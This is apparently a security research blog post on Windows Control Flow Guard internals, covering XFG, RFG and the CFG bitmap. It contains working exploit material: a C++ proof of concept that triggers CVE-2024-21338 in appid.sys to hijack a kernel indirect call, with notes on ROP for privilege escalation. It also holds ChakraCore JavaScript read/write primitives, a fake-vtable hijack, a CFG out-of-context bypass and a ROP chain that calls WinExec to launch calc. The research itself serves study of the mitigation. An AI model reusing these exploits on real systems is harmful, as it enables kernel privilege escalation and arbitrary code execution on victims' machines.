# CFI (Control Flow Integrity) mitigations : How many valid functions do we actually have

## 0x00. Ground Zero

In this blog, I will be discussing CFG and all the backstory behind it, although this was mostly covered by other researchers, I will be also including my way of finding CFG valid functions with in detail explanation of the bitmap, which I wasn't able to find enough resources about on the internet. I have wrote a script here which shows you all the functions that can be called inside the sandbox and are CFG allowed, which I will also be using to prove that it works using ChakraCore, since it's easier to demonstrate that way. I will not get into the details of the exploit, rather explaining how the functions were found, bitmap, and proof that they are actually called via Windbg.

As mentioned, this blog will include a browser exploit example and an example in a vulnerable driver, being appid.sys.

**Note that I initially got the idea for this blog through browser exploitation, since some functions can't be called from inside the browser sandbox and some others not allowed by CFG, so the main idea of this blog is to show how and what I have found, but it will also include my own research of what CFG is along side XFG and RFG since it's part of what I am trying to show. Please also note that although this is my own research, there are plenty of resources on the internet explaining them that could be much better than this, since as mentioned, explaining them is not really the main goal.**

CFG was first introduced In 2013 when Windows 8.1 specifically update 3 was introduced. CFG basically restricts where an indirect call can jump at runtime, which can stop attackers from redirecting execution to shellcode or ROP. 

For a more in detail description, you can look at [Microsoft's definition of CFG here](https://learn.microsoft.com/en-us/windows/win32/secbp/control-flow-guard).

## 0x01. Reversing CFG (from ntoskrnl.exe)

Note that we can compile a binary with CFG via the following flag : `/guard:cf`.

Let's start by looking at the main CFG function called `nt!guard_dispatch_icall`. This is located in ntoskrnl.exe (nt) and in IDA, this is what is shows :

<img width="960" height="406" alt="image" src="https://github.com/user-attachments/assets/0a6cc977-6f50-4f7d-9e09-da778d444638" />

Where `_guard_dispatch_icall$thunk$10345483385596137414` is what it is called IDA. These are compiler generated thunks, and they are small wrapper functions that MSVC creates to handle different calling contexts before jumping to the real CFG validator. The numeric suffix is a hash used to disambiguate multiple thunks for the same function and carries no semantic meaning. The actual CFG validation logic lives in the base function `guard_dispatch_icall`, which the thunks ultimately jump to. When reversing, follow the thunk's `jmp` to reach the real implementation.

So, we will jump to `_guard_dispatch_icall_no_overrides` :

<img width="2350" height="1067" alt="image" src="https://github.com/user-attachments/assets/8ab6f79f-99d8-47ce-8ce1-8ededf353874" />


If we look at windbg's dump, we see that it directly shows us the `_guard_dispatch_icall_no_overrides` as `guard_dispatch_icall`. So if you run :


```
u nt!guard_dispatch_icall
```

We will see the following :

<img width="878" height="564" alt="image" src="https://github.com/user-attachments/assets/d939c0bb-4135-4405-b0ea-5732c26c3a3e" />

Which matches our IDA results.
### 0x01.1 CFG bitmap

This is a long story, but in summary, it confirms whether the address in rax is valid via the logic found below (same image as above but in IDA) :

<img width="661" height="632" alt="image" src="https://github.com/user-attachments/assets/81069aa0-924a-4e4a-885b-fd7858438330" />

Here is the decompiled code :

```cpp
__int64 __fastcall LdrpDispatchUserCallTarget()
{
  unsigned __int64 v0; // rax
  __int64 v1; // r11
  unsigned __int64 v2; // r10

  v1 = *(_QWORD *)(qword_18017E388 + 8 * (v0 >> 9));
  v2 = v0 >> 3;
  if ( (v0 & 0xF) != 0 )
  {
    v2 &= ~1uLL;
    if ( !_bittest64(&v1, v2) )
      return LdrpHandleInvalidUserCallTarget();
  }
  else if ( _bittest64(&v1, v2) )
  {
    return ((__int64 (*)(void))v0)();
  }
  if ( _bittest64(&v1, v2 | 1) )
    return ((__int64 (*)(void))v0)();
  return LdrpHandleInvalidUserCallTarget();
}
```

But if we were to show that mathematically in another way, I would say :

We first have r10 store our address (from `rax`), and r11 (the `LdrSystemDllInitBlock` in the browser).

```
rax is first shifted to the right by 9
rax*8 then added with r11 (LdrSystemDllInitBlock)
then rax (the orginial input) is moved in r11
rax shifted to the right by 3
al tested with 0f (if/switch statement)
if the result from the test is 0 or 1, another branch is executed
```

The main goal as someone looking to achieve code execution as the end goal is basically for the `jmp rax` instruction to be executed with your address in `rax`. 

For us, we can validate whether what we are trying to call is a valid call or not. And this will be covered in more details in the final chapter. But for now, just know that CFG doesn't allow any address/function in rax to have the chance to be executed via `jmp rax`.

### 0x01.2 Other CFG functions

If we look other CFG functions, we see the following naming convention `_guard_dispatch_icall_nop`. (Which is a NOP variant when CFG is disabled)

If we look at it in IDA, we see the following format :

```cpp
__int64 __fastcall guard_dispatch_icall_nop()
{
  __int64 (*v0)(void); // rax
  return v0();
}
```

Or, in assembly :


```cpp
_guard_dispatch_icall_nop proc near
jmp     rax
_guard_dispatch_icall_nop endp
```

<img width="1985" height="700" alt="image" src="https://github.com/user-attachments/assets/3a4c8d9a-c232-4884-ba49-7bf09d3ddb84" />

And as we can clearly see, we jmp to rax, where rax is an address passed at some point in the binary.

Here is how it looks like in windbg :

```
kd> u fffff805`9b4b4b20
nt!guard_dispatch_icall_nop:
fffff805`9b4b4b20 ffe0            jmp     rax
```

<img width="822" height="503" alt="image" src="https://github.com/user-attachments/assets/93c9c9d0-d094-43f7-9e98-5f4528d407ef" />


 Here is a list of all the funcitons/methods related to CFG :

```
nt!guard_check_icall_nop
nt!_guard_dispatch_icall_fptr
nt!_guard_check_icall_fptr
```

Later on we will see how this can lead to Arbitrary read or write which can also achieve LPE.

After the 24H2 update, I found the naming of CFG has changed to `KscpCfgDispatchUserCallTargetEsSmep`, which has the same functionality, but rather a kernel routine. I found this by testing some stuff with the appid.sys driver. More on that when we get into that chapter.

## 0x02. Reversing XFG 

XFG functions similarly to CFG, but the main difference is that it calls `__guard_dispatch_icall_fptr`, which is 

<img width="1734" height="466" alt="image" src="https://github.com/user-attachments/assets/fd1c2282-4642-4ab7-9d60-f0b0dd073f62" />

If we were to examine XFG from windbg, we will some options we have :

<img width="1201" height="359" alt="image" src="https://github.com/user-attachments/assets/36f52692-f270-41aa-ac72-dc6cd261657d" />

We can first inspect the base XFG function, which will tell us what it actually contains, being `nt!guard_xfg_dispatch_icall_nop` :

<img width="1520" height="321" alt="image" src="https://github.com/user-attachments/assets/f18ef8aa-c861-4fcb-8974-9989f807e8c4" />

Looking into `_guard_dispatch_icall_fptr`, we should know that it's going to be a pointer to something rather than an understandable disassembly, shown below :

<img width="1191" height="510" alt="image" src="https://github.com/user-attachments/assets/abcf6adf-f4c8-44ed-b60d-3a4eb4bbf706" />

We see that `_guard_dispatch_icall_fptr` points to `nt!KscpCfgDispatchUserCallTargetEsSmep`, which if we disassemble, we see that it just jumps to `rax` just like what a CFG normally does :

<img width="865" height="326" alt="image" src="https://github.com/user-attachments/assets/3b4402e2-31e0-420d-9dcc-b27100396d8b" />


Looking at our examine command again, we can see that there are also 3 other XFG functions :

```
kd> x nt!*XFG*
fffff805`9af52768 nt!_guard_xfg_dispatch_icall_fptr = <no type information>
fffff805`9af52770 nt!_guard_xfg_table_dispatch_icall_fptr = <no type information>
fffff805`9b4b4b50 nt!guard_xfg_dispatch_icall_nop (_guard_xfg_dispatch_icall_nop)
fffff805`9af52760 nt!_guard_xfg_check_icall_fptr = <no type information>
```

We started with `nt!guard_xfg_dispatch_icall_nop`, so we will disregard it now with the following remaining functions :


```
kd> x nt!*XFG*
fffff805`9af52768 nt!_guard_xfg_dispatch_icall_fptr = <no type information>
fffff805`9af52770 nt!_guard_xfg_table_dispatch_icall_fptr = <no type information>
fffff805`9af52760 nt!_guard_xfg_check_icall_fptr = <no type information>
```

Looking at all of them, we see the following :


<img width="1136" height="337" alt="image" src="https://github.com/user-attachments/assets/80a9f3f6-c454-4514-8681-24d0d09ff93e" />


`nt!_guard_xfg_check_icall_fptr` is the odd one out, since the other 2 call the `nt!guard_xfg_dispatch_icall_nop` which leads to the CFG instruction `jmp rax`.

looking more into `nt!_guard_xfg_check_icall_fptr`, we see that it points to `nt!EmpCheckErrataList`, which just contains a `ret 0` instruction :

<img width="887" height="232" alt="image" src="https://github.com/user-attachments/assets/10620799-4653-4420-affe-16ed40a959ff" />

## 0x03. RFG (Return Flow Guard)

Here is a great resource for more information about [RFG](https://eyalitkin.wordpress.com/2017/08/18/bypassing-return-flow-guard-rfg/). 
This mitigation has be discontinued from 2017 because it's a software based shadow stack. It suffered a lot of TOCTOU race conditions back in the day (when Microsoft had a mitigation bug bounty).

Return Flow Guard was Microsoft's attempt at backward edge protection, which is a software shadow stack that stored a copy of every return address on a separate stack. Before a function returned, RFG compared the return address on the real stack with its shadow copy. If they didn't match, the process was killed. We will cover more on this the browser exploit example chapter where we talk about how CFG is only forwards edge and not backwards edge. A way to bypass CFG is Overwriting a return address, which works with CFG because CFG is only forwards edge.

The problem with RFG was that the shadow stack lived in the same user mode address space as the process itself, with read/write permissions. If an attacker had an arbitrary write primitive, they could overwrite both the real return address and its shadow copy simultaneously, and the comparison would pass. Eyal Itkin in his blog demonstrated this using `GetCurrentThreadStackLimits`, a Windows API function that takes two output pointers and writes the stack base and stack limit to them. By passing the address of a return address on the real stack as one argument and the matching address on the shadow stack as the other, an attacker could overwrite both in a single function call that bypassed the validation entirely.

Beyond this, Microsoft's own internal red team found additional flaws in the design. The shadow stack could be located by scanning the process memory for predictable patterns. The TEB pointer appeared three times in a row on the stack, giving attackers a reliable fingerprint to find the thread context and from there the shadow stack. These fundamental weaknesses led Microsoft to deprecate RFG entirely, choosing instead to wait for Intel's hardware-backed implementation, CET (Control-flow-Enforcement Technology), where the shadow stack is protected by the CPU and not writable from user mode.

## 0x04. Appid.sys

In this chapter I will reversing appid.sys (as an example to demonstrate CFG) as of the CVE-2024-21338, and analyzing it in more detail. We will go through how the CFG call leads to code execution, which also leads to Privilege escalation. Once we are done with that, we will analyze the current version of appid.sys, looking for why the CVE will not work for the driver today. In addition to windbg minipulations (such as flipping the previous mode bit, etc) to show that it will still work if that patch was not implemeneted on the windows build 26H2.

The AppID Driver (`appid.sys`) is a Windows kernel-mode minifilter driver that identifies applications and enforces software restriction policies like AppLocker alongside the user-mode `AppIDSvc` service. Relying on the Filter Manager (`fltmgr.sys`), it intercepts process creation and image loads to verify cryptographic hashes, digital signatures, and file paths via its `\Device\AppID` IOCTL interface before allowing execution. Because it runs in kernel mode and exposes an IOCTL attack surface, it has also been targeted in local privilege escalation exploits such as the one we will cover later in this chapter.

***Note I may refer to kCFG here as CFG, where kCFG is kernel mode CFG*** 
### 0x04.1 Reversing appid as of CVE-2024-21338

Knowing that the vulnerability resides at IOCTL : 0x22A018u, we will need to find the DeviceIoControl dispatch function which will have all the possible IOCTL that can be called.
We already know that vulnerable code block is in `AppHashComputeImageHashInternal`. If we write the path, we would say the from IOCTL 0x22A018, we can access `AipSmartHashImageFile`, which then leads to `AppHashComputeFileHashesInternal`, then finally `AppHashComputeImageHashInternal` which will contain the call to CFG with the user input in `rax`.

For our case, the function responsible with handling I/O operations is called `AipDeviceIoControlDispatch`, and we can find the IOCTL code here :

<img width="991" height="430" alt="image" src="https://github.com/user-attachments/assets/d3fbaabd-ad6d-4f9d-bd86-1b07aff3c8e4" />

By synchronizing the assembly pane with the decompiled code pane, we can follow the assembly block until the call to the new function, being `AipSmartHashImageFile` :

<img width="1885" height="515" alt="image" src="https://github.com/user-attachments/assets/b1d06918-77c2-4fe2-a21a-7cec29ea07ab" />

<img width="1400" height="571" alt="image" src="https://github.com/user-attachments/assets/9fc77d4c-c41f-490a-87f0-ff9b01b9de9a" />

<img width="1066" height="541" alt="image" src="https://github.com/user-attachments/assets/7c79e7fe-73d6-45df-bd1b-39eed47a4c5c" />

<img width="378" height="251" alt="image" src="https://github.com/user-attachments/assets/ebb7d5a2-ffa1-4906-a1d7-1f3305c917d3" />

Looking more into the `AipSmartHashImageFile`, we will find another call to `AppHashComputeFileHashesInternal` shown below :

<img width="1073" height="673" alt="image" src="https://github.com/user-attachments/assets/58586b46-2e21-46fb-a1fa-a77e3ca2805c" />

We should then be able to find `AppHashComputeImageHashInternal` found below :

<img width="1409" height="552" alt="image" src="https://github.com/user-attachments/assets/5483ae6b-dcb0-43d9-ba4e-f166a011324c" />

Which will finally contain the call to the CFG, being called `_guard_dispatch_icall_fptr` :

<img width="1261" height="594" alt="image" src="https://github.com/user-attachments/assets/fbd13719-8710-44ad-8ad0-5eb98aa76d51" />

From the CFG chapter above, we know that this call leads to a jump to rax, where rax is the register that up to this point will hold the input data of the user.

### 0x04.2 Constructing the poc

Let's now construct a sample poc, showing that our input can be reached to this call, which will show a blue screen. We will also try to confirm if `LoadLibraryAStub` passes the check here instead of blue screening for the purposes of this blog. The main goal of this blog is to show and demonstrate CFG rather then develop a poc that leads to LPE, so I will not be providing the code in this blog. 

We already know that the target IOCTL is `0x22A018`. We can get the driver handle from `DriverEntry` as shown below :

<img width="1403" height="630" alt="image" src="https://github.com/user-attachments/assets/ba7ad199-9099-4a2e-8f93-d2cf289f23a1" />

We will also need to find the required size for the input in the I/O dispatch function.

<img width="489" height="201" alt="image" src="https://github.com/user-attachments/assets/34f4221a-9b46-4188-ae46-bd88f8f9ce5c" />

This is the IOCTL code check. Looking at the next blocks, we can find another comparison with `0x20`, which indicates that the size is at `[rdi+0x10]`. If the size  is equal `0x20`, it will jump to the call we are targeting shown below :

<img width="604" height="735" alt="image" src="https://github.com/user-attachments/assets/a9b58904-7a79-49c4-b374-2aed35b44a7c" />

<img width="1257" height="570" alt="image" src="https://github.com/user-attachments/assets/f959ed6f-4dae-48c5-b04a-238a6adda9aa" />

We can now construct the following poc :

```cpp
#include <iostream>
#include <Windows.h>
  
#define IOCTL_CODE 0x22A018
  
int main()
{
    HANDLE hDev = CreateFile(
        "\\\\.\\AppId",
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        OPEN_EXISTING,
        0,
        NULL
    );
    if (hDev == INVALID_HANDLE_VALUE){
        printf("[-] an issue with the driver has occured, error : %d\n", GetLastError());
        exit(1);
    }
  
    printf("Break at the call to CFG : appid!AppHashComputeImageHashInternal+7B\n");
    getchar();
  
    PDWORD64 InputBuffer = PDWORD64(VirtualAlloc(0, 0x1000, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE));
    memset(InputBuffer, 0, 0x1000);
    InputBuffer[0] = 0x0111121314151617; // 0x0 - 0x8
    InputBuffer[1] = 0x0; // 0x8 - 0x10
    InputBuffer[2] = 0x4141424243434444; // 0x10 - 0x18
    InputBuffer[3] = 0x4444444444444444; // 0x18 - 0x20
  
    DWORD br = 0;
    BOOL hResult = DeviceIoControl(
        hDev,
        IOCTL_CODE,
        (LPVOID)InputBuffer,
        0x20,
        NULL,
        0,
        &br,
        NULL
    );
}
```

Running the poc we get a BSOD. If we further analyze the BSOD in windbg, we see that the value in rax is our `0x4141424243434444`. Running `!analyze -v` will show us the following :


<img width="862" height="377" alt="image" src="https://github.com/user-attachments/assets/e679e92f-0059-45a6-8c42-f6c0e1846fc8" />

The main reason behind the BSOD is because rax was pointing at an address that is invalid, so moving it to be rax's address will lead to this BSOD. The fix is one line, we can instead of using `InputBuffer` alone, we can create a new variable and use the `&` prefix, which basically means a pointer to the value currently in `InputBuffer[3]`, which is the new variable, which contains our hex value. So in that case, rax will point to an address which will point to our `0x4141424243434444`, hence passing this check and jumping to the CFG function.

Like so :

```cpp
    DWORD64 var = 0x4141424243434444;
    PDWORD64 InputBuffer = PDWORD64(VirtualAlloc(0, 0x1000, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE));
    memset(InputBuffer, 0, 0x1000);
    InputBuffer[0] = 0x0111121314151617; // 0x0 - 0x8
    InputBuffer[1] = 0x0; // 0x8 - 0x10
    InputBuffer[2] = reinterpret_cast<DWORD64>(&var); // 0x10 - 0x18 | Where this is var that points to 0x4141424243434444
    InputBuffer[3] = 0x4444444444444444; // 0x18 - 0x20
```


<img width="1009" height="790" alt="image" src="https://github.com/user-attachments/assets/d075460d-b9d9-4af6-9655-607588b3839a" />

If we were to start doing ROP here, it will be executed. We will need to create a stack frame and add our rop which will mainly use either PreviousMode or CreateIoRing to escalate to `NT Authority`, leading to a full privilege escalation as demonstrated below :


<img width="1101" height="483" alt="image" src="https://github.com/user-attachments/assets/242acdde-be62-4fea-93fb-b35dfb8665db" />


### 0x04.3 Reversing appid as of 26H2

Since we already know where to look, we will see that everything is almost the same apart from one thing :

<img width="544" height="329" alt="image" src="https://github.com/user-attachments/assets/9f8a4d42-a15d-48f9-a1fc-9aca8946962a" />

Although the size is checked, if we look right before the size check, we see that there is a prior check with `PreviousMode`, and it is a bit in the KTHREAD structure at an offset of `0x232` as of 26H2, and it has 2 possibilites, '1' being user mode, and '0' being kernel mode. Of course, since we are executing from user mode, it is not possible to make the binary pass that point. That's unless we do some windbg manipulations to see if we can reach CFG. Using the same binary as before, we will run it and intercept the call right before the call to the `ExGetPreviousMode` function to make sure we overwrite our own bit.

<img width="859" height="524" alt="image" src="https://github.com/user-attachments/assets/43a90266-9fa3-4700-b5e6-60ba810f54ea" />

We are now operating as a kernel process.

If we were to set a breakpoint right before the CFG call, we see that we indeed pass everything.

<img width="901" height="704" alt="image" src="https://github.com/user-attachments/assets/27626c86-344c-470a-8549-24c72509c759" />

The poc still works, it's just the check that kills the process if it's user mode.

But more interestingly, as we mentioned in the CFG chapter that it is now called `KscpCfgDispatchUserCallTargetEsSmep`, instead of `_guard_dispatch_icall`.

It does the exact same thing but just a change in the name as shown in the following disassembly :

<img width="790" height="244" alt="image" src="https://github.com/user-attachments/assets/89611b8b-ec08-43bb-aa9b-de30f3ab301a" />

Stepping into the function, we will see the `jmp rax` instruction which leads to a bug check via CFG.

<img width="784" height="349" alt="image" src="https://github.com/user-attachments/assets/34f6a604-3546-4fa0-8d96-96d57988dad8" />

The conclusion I have reached is that the only thing that has changed in this driver is the PreviousMode check, which checks only allows an actual kernel process to access and contact the driver.

It could be used as a way to stay persistent assuming you already operate in the kernel. This may be pointless if you already have write in the kernel.

## 0x05. Browser exploit example

For the final example, I will be demonstrating my CVE in my older blog found [here](https://0xauto.gitbook.io/0xauto-docs/browser-exploitation/cve20190567), specifically talking about how CFG works in the browser, also covering the possible bypass techniques here.

As of now, I will be mostly talking about the out of context call method of bypassing CFG, just because I am just trying to only proof that the API function call happens. Then, I will overwrite the return address to pop a calc, not necessarily walking through it and how to develop it (for a later blog).

This will work with chakracore and not MS edge because it has the following enabled mitigation (mentioned from a very high level view):

- ACG (Arbitrary code guard) Which is a mitigation specifically in Microsoft edge.
- You can't spawn child processes in edge
- You will need to escape the browser sandbox

We will cover the CFG bitmap in edge since chakracore doesn't support it, then we will shift to chakracore to demonstrate that poping a calc in chakra with no mitigations is easy.

From where we left off, we were supposed to create the Read and Write helper functions that would make it easier to preform these tasks :

```js
function readPtr(addr) {
    dv1.setUint32(0x38, addr & 0xFFFFFFFF, true);
    dv1.setUint32(0x3C, (addr / 0x100000000) & 0xFFFFFFFF, true);
    var value = SignedDwordToUnsignedDword(dv2.getInt32(0, true));
    value += SignedDwordToUnsignedDword(dv2.getInt32(4, true)) * 0x100000000;
    return value;
}

function writePtr(addr, value) {
    dv1.setUint32(0x38, addr & 0xFFFFFFFF, true);
    dv1.setUint32(0x3C, (addr / 0x100000000) & 0xFFFFFFFF, true);
    dv2.setInt32(0, value & 0xFFFFFFFF, true);
    dv2.setInt32(4, (value / 0x100000000) & 0xFFFFFFFF, true);
}
```

These are quite the same thing in the blog, just but into a function that will enable us to read and write in a more neat way.

Let's start by trying to gain control of the RIP pointer.


```js

  . . .
    fakeVtable = bufferAddr + 0x1000;
    for(i = 0; i < 0x80; i++)
    {
        funcPtr = readPtr(vtableAddr + i * 8);
        writePtr(fakeVtable + i* 8, funcPtr);
    }
    writePtr(fakeVtable + 0xb0, 0x414141414141);
  
    dv1.setInt32(0, fakeVtable  & 0xFFFFFFFF, true);
    dv1.setInt32(4, (fakeVtable / 0x100000000) & 0xFFFFFFFF, true);
    Math.sin(1);
    dv2.hasitem(0x4242);
  
}
  
function readPtr(addr)
{
    dv1.setUint32(0x38, addr & 0xFFFFFFFF, true);
    dv1.setUint32(0x3C, (addr / 0x100000000) & 0xFFFFFFFF, true);
    var value = SignedDwordToUnsignedDword(dv2.getInt32(0, true));
    value += SignedDwordToUnsignedDword( dv2.getInt32(4, true)) * 0x100000000;
    return value;
}
  
function writePtr(addr, value)
{
    dv1.setUint32(0x38, addr & 0xFFFFFFFF, true);
    dv1.setUint32(0x3C, (addr / 0x100000000) & 0xFFFFFFFF, true);
  
    dv2.setInt32(0, value & 0xFFFFFFFF, true);
    dv2.setInt32(4, (value / 0x100000000) & 0xFFFFFFFF, true);
}
 . . .
```

If add this to our poc and run it, we see our 0x41s are in rax, gaining control of RIP :

<img width="1582" height="401" alt="image" src="https://github.com/user-attachments/assets/031f39e7-7240-4e35-b079-40d80dd4f3b5" />


And since we are talking about CFG, we must talk about what `ntdll!LdrpDispatchUserCallTargetES`.

Firstly, there are 2 types of it, `LdrpDispatchUserCallTargetES` and `LdrpDispatchUserCallTarget`, and the difference is the `ES` stands for `Export Suppression`.

<img width="1854" height="746" alt="image" src="https://github.com/user-attachments/assets/04c8fdb6-dcde-44f1-8be4-084cf507b885" />

Both are exactly the same thing. But let's get into what they actually are.

This is the CFG bitmap. Fast forward to the next chapter for more information about it.

From here, we will start with chakracore.

Let's start by showing how an Out-Of-Context call works. 

CFG validates that an indirect call target is a valid function entry point. But it doesn't check whether that function is the correct target for that specific call site. This means if an attacker has the ability to overwrite a function pointer, they can redirect it to any function that is in the CFG bitmap and not just the original one.

When a program makes an indirect call, CFG steps in and checks the bitmap to check if it's a valid target. If the bit is set, the call goes through. If not, the process is killed. The issue is, that's the only question CFG asks. It checks if the target is valid. It never checks which function this specific call site is supposed to reach.

So if an attacker has the ability to overwrite a function pointer, they can redirect it to any function that has its bit set in the bitmap. In our case, we overwrote a vtable entry with the address of `LoadLibraryAStub`. When the program made its indirect call through that vtable slot, CFG checked the bitmap, found that `LoadLibraryAStub` is a valid function entry point, and let the call go through.

`LoadLibraryAStub` was never supposed to be called from that vtable slot. But CFG has no way to know that.  The function itself is legitimate. The context it's being called from is not, and that's basically the out-of-context bypass.

```cpp
    kernel32Addr = readPtr(chakraBase + 0x46B048);
    kernel32Base = kernel32Addr - 0x15da0;
    loadlibstub = kernel32Base + 0x1ec50;
```

Where LoadLibraryAStub is very known function that is allowed by CFG as mentioned above.

What is happening here is that we are overwriting the vftable, CFG will eventually hit the LoadLibraryAStub function where CFG will check of the function is a valid CFG function. Assuming it is allowed, it should execute it regardless of parameters.

To confirm this, we will need to attach the program to windbg. Once that is done, we will directly set a breakpoint to kernel32!LoadLibraryAStub, which if we press `g` or "go", should break at the call to LoadLibraryAStub, confirming that the function is firstly allowed, and secondly that it was actually called.

Let's start!

<img width="1011" height="665" alt="image" src="https://github.com/user-attachments/assets/77ab2326-e3a1-4a05-83cd-8484f628a299" />

And as mentioned, we will set a breakpoint at `kernel32!LoadLibraryAStub` :

```
bp kernel32!LoadLibraryAStub
```

And then, we will hit `g` :

<img width="1308" height="719" alt="image" src="https://github.com/user-attachments/assets/d5d7c275-012d-41aa-8622-9d2b8511ec82" />

We have now an "Out of context" bypass.

For the ChakraCore binary, we can also attempt to call something like VirtualAlloc, called "VirtualAllocStub", which will also break :

<img width="1237" height="270" alt="image" src="https://github.com/user-attachments/assets/afa54bae-aee6-4ebf-a852-c56e695e2f6b" />
<img width="596" height="332" alt="image" src="https://github.com/user-attachments/assets/a747b1c2-912c-4f14-80df-6d10fe9fdf30" />
<img width="1306" height="631" alt="image" src="https://github.com/user-attachments/assets/e5896522-9dc6-4a8f-a9fe-9891798baa97" />

Recall that this is possible from chakracore because we don't really have any mitigations.

But if we were to run this in MS edge, we will not be able to call VirtualAlloc. Meaning, that it will not hit. This is what the next chapter will talk about. But to proof it, It will be shown below :

<img width="1196" height="538" alt="image" src="https://github.com/user-attachments/assets/870ae9bd-416e-4fe3-9431-7d97fcb62bba" />

<img width="782" height="465" alt="image" src="https://github.com/user-attachments/assets/50ad8bf2-08a0-40c8-b2cf-7e004b057000" />

<img width="823" height="413" alt="image" src="https://github.com/user-attachments/assets/84831fbf-4047-4f7d-a5ff-b8cf798b2f82" />

And that's the failure. Again, this is due to the CFG not allowing specific functions.

For now, since we have some allowed function due to the limitations of chakracore, we can attempt to pop a calc!

Now, we will pivot to `Return Address Overwrite`, which is another technique that can be used to bypass CFG. This requires a stack leak, then locating a stable return function which is to be overwritten.

To do that, we will need to do ROP and after some testing, `Winexec` can be called through kernel32 leading to easy execution of calc.

First, we find the required gadgets from ChakraCore.dll via rp-win.exe. Then, we find the offset of `winexec` :

<img width="803" height="522" alt="image" src="https://github.com/user-attachments/assets/749e97b4-15e9-4231-b7e2-1ee05d5dfbf7" />

Being `kernel32+0x5F0E0`.

Let's now leak the stack address. We will first need to locate a global variable, then find a stack address. After finding that stack address, we should confirm if it's within the stack scope via the `!teb` command, which shows the stack range :

<img width="502" height="369" alt="image" src="https://github.com/user-attachments/assets/8ea7435c-fc3f-4483-8add-caee517d085f" />


And after finding the suitable gadgets, we can construct the following ROP chain, which I will explain in a second :

```js
    var pop_rax     = chakraBase + 0x1736b;
    var pop_rcx     = chakraBase + 0x280df;
    var pop_rdx     = chakraBase + 0x59caa;
    var jmp_rax     = chakraBase + 0xe0c4;
    var data_slot   = chakraBase + 0x5CB000;
    var winexec     = kernel32Base + 0x5F0E0;

    writePtr(data_slot, 0x636c6163);
    
    var rop = stackAddr;
    var ret_gadget  = chakraBase + 0x1736c;

    writePtr(rop, ret_gadget); rop += 0x8;
    writePtr(rop, pop_rcx); rop += 0x8;
    writePtr(rop, data_slot); rop += 0x8;
    writePtr(rop, pop_rdx); rop += 0x8;
    writePtr(rop, 0x00000000); rop += 0x8;
    writePtr(rop, pop_rax); rop += 0x8;
    writePtr(rop, winexec); rop += 0x8;
    writePtr(rop, jmp_rax); rop += 0x8;
```

And finally, we spawn a calc :

<img width="1326" height="829" alt="image" src="https://github.com/user-attachments/assets/fec9041f-186a-49a5-a7cf-d757ba1eeeba" />


This was not intended for walkthrough purposes, it's all directed to this next chapter.


## 0x06. Finding the functions that are not allowed in CFG

For the final chapter, we will cover more the bitmap, and how I utilized it to create the program that will list all the CFG valid functions. I will also be using the example from the previous chapter (the browser exploit) to show how it works and confirm that the functions mentioned are actually indeed valid. 

First, let's run the binary and demonstrate the bitmap with an allowed function as an example compared to another function that is not allowed :



<img width="391" height="169" alt="image" src="https://github.com/user-attachments/assets/f8c4ca44-aaf3-40d6-8f60-30faa8a3a645" />

I will demonstrate with what is the expected result with the allowed function `VerifyConsoleIoHandle`, and the disallowed function `VirtualAllocStub` .

Recall the structure from `ldrp` :

```
ntdll!LdrpDispatchUserCallTargetES:
00007ffb`acccf210 4c8b1d69910e00  mov     r11,qword ptr [ntdll!LdrSystemDllInitBlock+0xb0 (00007ffb`acdb8380)]
00007ffb`acccf217 4c8bd0          mov     r10,rax
00007ffb`acccf21a 49c1ea09        shr     r10,9
00007ffb`acccf21e 4f8b1cd3        mov     r11,qword ptr [r11+r10*8]
00007ffb`acccf222 4c8bd0          mov     r10,rax
00007ffb`acccf225 49c1ea03        shr     r10,3
00007ffb`acccf229 a80f            test    al,0Fh
00007ffb`acccf22b 7508            jne     ntdll!LdrpDispatchUserCallTargetES+0x25 (00007ffb`acccf235)
00007ffb`acccf22d 4d0fa3d3        bt      r11,r10
00007ffb`acccf231 7319            jae     ntdll!LdrpDispatchUserCallTargetES+0x3c (00007ffb`acccf24c)
00007ffb`acccf233 ffe0            jmp     rax
00007ffb`acccf235 490fbaf200      btr     r10,0
00007ffb`acccf23a 4d0fa3d3        bt      r11,r10
00007ffb`acccf23e 730c            jae     ntdll!LdrpDispatchUserCallTargetES+0x3c (00007ffb`acccf24c)
00007ffb`acccf240 4983ca01        or      r10,1
00007ffb`acccf244 4d0fa3d3        bt      r11,r10
00007ffb`acccf248 7302            jae     ntdll!LdrpDispatchUserCallTargetES+0x3c (00007ffb`acccf24c)
00007ffb`acccf24a ffe0            jmp     rax
00007ffb`acccf24c 41ba01000000    mov     r10d,1
00007ffb`acccf252 e919feffff      jmp     ntdll!LdrpHandleInvalidUserCallTarget (00007ffb`acccf070)
```

<img width="937" height="370" alt="image" src="https://github.com/user-attachments/assets/eaa91fbb-afcf-485f-86e7-6969fe67cb66" />

It first starts with `mov r11,qword ptr [ntdll!LdrSystemDllInitBlock+0xb0]`, which is the value moved into r11 for later use. r10 is rax, where rax is our input.

Assuming our input is `VerifyConsoleIoHandle`, I will explain it below to make it easy to understand :

The first Instruction being `shr r10,9`, will do the following to our function :

```
? kernel32!VerifyConsoleIoHandle >> 9
```

Then, r11 will hold the value of r11 (which is `ntdll!LdrSystemDllInitBlock+0xb0`), then add that r11 to the multiplication of r10 with 8 :

```
? poi(ntdll!LdrSystemDllInitBlock+0xb0) + kernel32!VerifyConsoleIoHandle * 8
```

And this will be the value of r11 until the last step, which is the most important one.

Then rax (which is `ntdll!LdrSystemDllInitBlock+0xb0`) is moved again into r10 to shift right by 3 :

```
? kernel32!VerifyConsoleIoHandle >> 3
```

and finally, the result from r10 (`? kernel32!VerifyConsoleIoHandle >> 3`) is done with a modulus operation 0x40 :

```
? (? kernel32!VerifyConsoleIoHandle >> 3) mod 40
```

Later, we see t he `bt` (bit test) instruction and it works like this:

`bt r11, r10` takes the value in R10, does `R10 mod 64` (since R11 is a 64-bit QWORD), and tests that specific bit in R11.

So if `(VerifyConsoleIoHandle >> 3) mod 0x40` = `0xa`:

- `0xa` = 10 in decimal
- `bt` checks bit 10 in the bitmap QWORD

To verify manually in WinDbg, say the bitmap QWORD loaded into R11 is:

```
r11 = 0x0000000000000400
```

Convert to binary:

```
0000 0000 0000 0000 0000 0000 0000 0000
0000 0000 0000 0000 0000 0100 0000 0000
                          ^
                        bit 10 = 1 → ALLOWED
```

If instead the QWORD was:

```
r11 = 0x0000000000000000
```

Then bit 10 = 0 is BLOCKED and it takes the `jae` jump to `LdrpHandleInvalidUserCallTarget`.

We can do the following in windbg :

```
? (r11 >> 0xa) & 1
```

